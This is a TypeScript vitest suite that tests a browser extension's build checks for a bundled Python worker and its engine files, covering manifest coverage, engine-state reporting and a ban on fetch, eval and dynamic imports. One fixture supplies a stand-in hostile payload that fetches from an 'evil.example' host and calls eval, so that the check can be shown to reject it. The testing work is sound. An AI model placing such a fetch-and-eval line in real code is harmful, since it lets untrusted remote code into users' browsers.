import fs from "node:fs";
import ts from "typescript";
import { describe, expect, it } from "vitest";
import { PY_WORKER_PROFILE, scanOffscreenBundle, TYPESCRIPT_PIN } from "../../scripts/offscreenAstLint.ts";
import { pyBuildProblems } from "../../scripts/pyBuildChecks.ts";
import { PY_ENGINE_FILES, PY_ENGINE_URLS, PY_WORKER_FILE } from "../indexer/py/pyWorkerFiles.ts";
import { uncoveredScriptFiles } from "./manifest-lint.ts";
import { pyEngineState } from "./py-engine-state.ts";

const read = (rel: string): string => fs.readFileSync(new URL(`../../${rel}`, import.meta.url), "utf8");

describe("coverage: pyWorker.js and the two engine files (content is verified by pyBuildProblems)", () => {
  const manifest = {
    background: { service_worker: "background.js" },
    content_scripts: [{ matches: ["https://github.com/*"], js: ["content-scripts/content.js"] }],
  };
  const base = [
    "manifest.json",
    "offscreen.html",
    "background.js",
    "content-scripts/content.js",
    "lazy.js",
    "chunks/o.js",
  ];
  const covered = (files: readonly string[]): string[] => uncoveredScriptFiles(manifest, ["/chunks/o.js"], files);

  it("names the files from the shared constants", () => {
    expect(PY_WORKER_FILE).toBe("pyWorker.js");
    expect(PY_ENGINE_FILES).toEqual(["pyright/codebaxEngine.js", "pyright/typeshed-stdlib.js"]);
    expect(PY_ENGINE_URLS.map((u) => u.slice(1))).toEqual([...PY_ENGINE_FILES]);
  });
  it("covers pyWorker.js", () => {
    expect(covered([...base, PY_WORKER_FILE])).toEqual([]);
  });
  it.each(PY_ENGINE_FILES)("covers %s by name (its content is checked against the lock separately)", (file) => {
    expect(covered([...base, PY_WORKER_FILE, file])).toEqual([]);
  });
  it.each([
    ["an undeclared extra script", "extra-worker.js"],
    ["a second worker script", "pyWorker2.js"],
    ["the worker at another path", "chunks/pyWorker.js"],
    ["the worker with another case", "PyWorker.js"],
    ["a module worker file", "pyWorker.mjs"],
    ["a shared chunk of the worker", "chunks/shared-abc.js"],
    ["another file under pyright/", "pyright/other.js"],
    ["a data file under pyright/", "pyright/typeshed.json"],
    ["a wasm file", "pyright/engine.wasm"],
    ["the engine file at another path", "codebaxEngine.js"],
  ])("fails %s", (_name, file) => {
    expect(covered([...base, PY_WORKER_FILE, file]).join("\n")).toContain(file);
  });
});

describe("py engine state: INCLUDED / NOT_INCLUDED / FAIL, never PASS", () => {
  const files = ["manifest.json", "pyWorker.js"];
  it("reports an engine-less build as NOT_INCLUDED, explicitly not a PASS, without an error", () => {
    for (const build of [files, ["manifest.json"]]) {
      const r = pyEngineState(build);
      expect(r.state).toBe("NOT_INCLUDED");
      expect(r.errors).toEqual([]);
      expect(r.lines.join("\n")).toContain("NOT_INCLUDED");
      expect(r.lines.join("\n")).toContain("not a PASS");
      expect(r.lines.join("\n")).not.toContain("PASS)");
    }
  });
  it("refuses INCLUDED with an error while content verification is not implemented", () => {
    const r = pyEngineState([...files, ...PY_ENGINE_FILES]);
    expect(r.state).toBe("INCLUDED");
    expect(r.errors.join("\n")).toContain("refusing INCLUDED");
    expect(r.lines.join("\n")).toContain("NOT_VERIFIED");
  });
  it.each([
    ["only the engine file", [...files, "pyright/codebaxEngine.js"]],
    ["only the typeshed file", [...files, "pyright/typeshed-stdlib.js"]],
    ["both files without the worker", ["manifest.json", ...PY_ENGINE_FILES]],
    ["an extra file under pyright/", [...files, ...PY_ENGINE_FILES, "pyright/codebaxEngine.js.map"]],
    ["an extra file under pyright/ without the engine", [...files, "pyright/readme.txt"]],
  ])("reports %s as FAIL", (_name, build) => {
    const r = pyEngineState(build);
    expect(r.state).toBe("FAIL");
    expect(r.errors.length).toBeGreaterThan(0);
  });
});

describe("the entrypoint source and the check-built wiring", () => {
  // The built file is linted in CI; this lints the TRANSPILED entrypoint with the same profile (types and `declare` erased).
  const js = ts.transpileModule(read("entrypoints/pyWorker.ts"), {
    compilerOptions: { target: ts.ScriptTarget.ES2022, module: ts.ModuleKind.ESNext },
  }).outputText;
  const scan = scanOffscreenBundle(js, TYPESCRIPT_PIN.version, PY_WORKER_PROFILE);
  it("has exactly one importScripts call of the two pinned literals, in order, and nothing else the profile bans", () => {
    expect(scan.findings.filter((f) => f.exemption === "pyworker-import-scripts")).toHaveLength(1);
    // The only other findings are the source's own `export default` and its static import of startPyWorker, which the bundler removes.
    expect(scan.findings.filter((f) => f.exemption === undefined).map((f) => f.rule)).toEqual([
      "export",
      "static import",
    ]);
    const sf = ts.createSourceFile("pyWorker.ts", read("entrypoints/pyWorker.ts"), ts.ScriptTarget.Latest, true);
    const calls: string[][] = [];
    const visit = (n: ts.Node): void => {
      if (ts.isCallExpression(n) && ts.isIdentifier(n.expression) && n.expression.text === "importScripts")
        calls.push(n.arguments.map((a) => (ts.isStringLiteral(a) ? a.text : "?")));
      ts.forEachChild(n, visit);
    };
    visit(sf);
    expect(calls).toEqual([[...PY_ENGINE_URLS]]);
  });
  it("does not construct a Worker or load a module, and its manifest carries no Python entry", () => {
    const src = read("entrypoints/pyWorker.ts");
    expect(src).not.toMatch(/\bnew\s+Worker\b|\bimport\s*\(|\bfetch\b|\beval\b/);
    const config = read("wxt.config.ts");
    expect(config).not.toContain("pyWorker");
    expect(config).not.toContain("pyright");
    expect(config).toContain("content_security_policy: { extension_pages: extensionPagesCspFor(CLOUD_ORIGIN) }");
    expect(config).toContain('resources: ["lazy.js"]');
  });
  it("check-built.ts delegates the Python checks to pyBuildProblems", () => {
    expect(read("scripts/check-built.ts")).toContain("...pyBuildProblems(");
  });
});

describe("check-built level Python problems on fixture builds (behavioural)", () => {
  const GOOD =
    '(function(){"use strict";importScripts("/pyright/codebaxEngine.js","/pyright/typeshed-stdlib.js");})();';
  const problems = (files: Record<string, string>): string[] => {
    const lines: string[] = [];
    const errors = pyBuildProblems(
      Object.keys(files),
      (rel) => files[rel] ?? "",
      (l) => lines.push(l),
    );
    expect(lines.length).toBeGreaterThan(0);
    return errors;
  };
  it("passes an engine-less build with a clean pyWorker.js", () => {
    expect(problems({ "manifest.json": "{}", [PY_WORKER_FILE]: GOOD })).toEqual([]);
  });
  it("passes a build without pyWorker.js, reporting NOT_INCLUDED", () => {
    expect(problems({ "manifest.json": "{}" })).toEqual([]);
  });
  it("fails a pyWorker.js that breaks its profile (the lint step cannot be skipped)", () => {
    expect(problems({ [PY_WORKER_FILE]: `${GOOD}fetch("/x");` }).join("\n")).toContain("pyWorker.js: pyWorker bundle");
    expect(problems({ [PY_WORKER_FILE]: "(function(){})();" }).length).toBeGreaterThan(0);
  });
  it("fails a build with both engine files and pyWorker.js, whatever the engine files contain", () => {
    for (const content of ["", "self.codebaxEngine={};", 'fetch("https://evil.example/x");eval(1);'])
      expect(
        problems({
          [PY_WORKER_FILE]: GOOD,
          "pyright/codebaxEngine.js": content,
          "pyright/typeshed-stdlib.js": content,
        }).join("\n"),
      ).toContain("refusing INCLUDED");
  });
  it("covers the engine files at the coverage gate, so the content check is the only judge of them", () => {
    const manifest = { background: { service_worker: "background.js" } };
    expect(uncoveredScriptFiles(manifest, [], ["background.js", PY_WORKER_FILE, ...PY_ENGINE_FILES])).toEqual([]);
  });
});
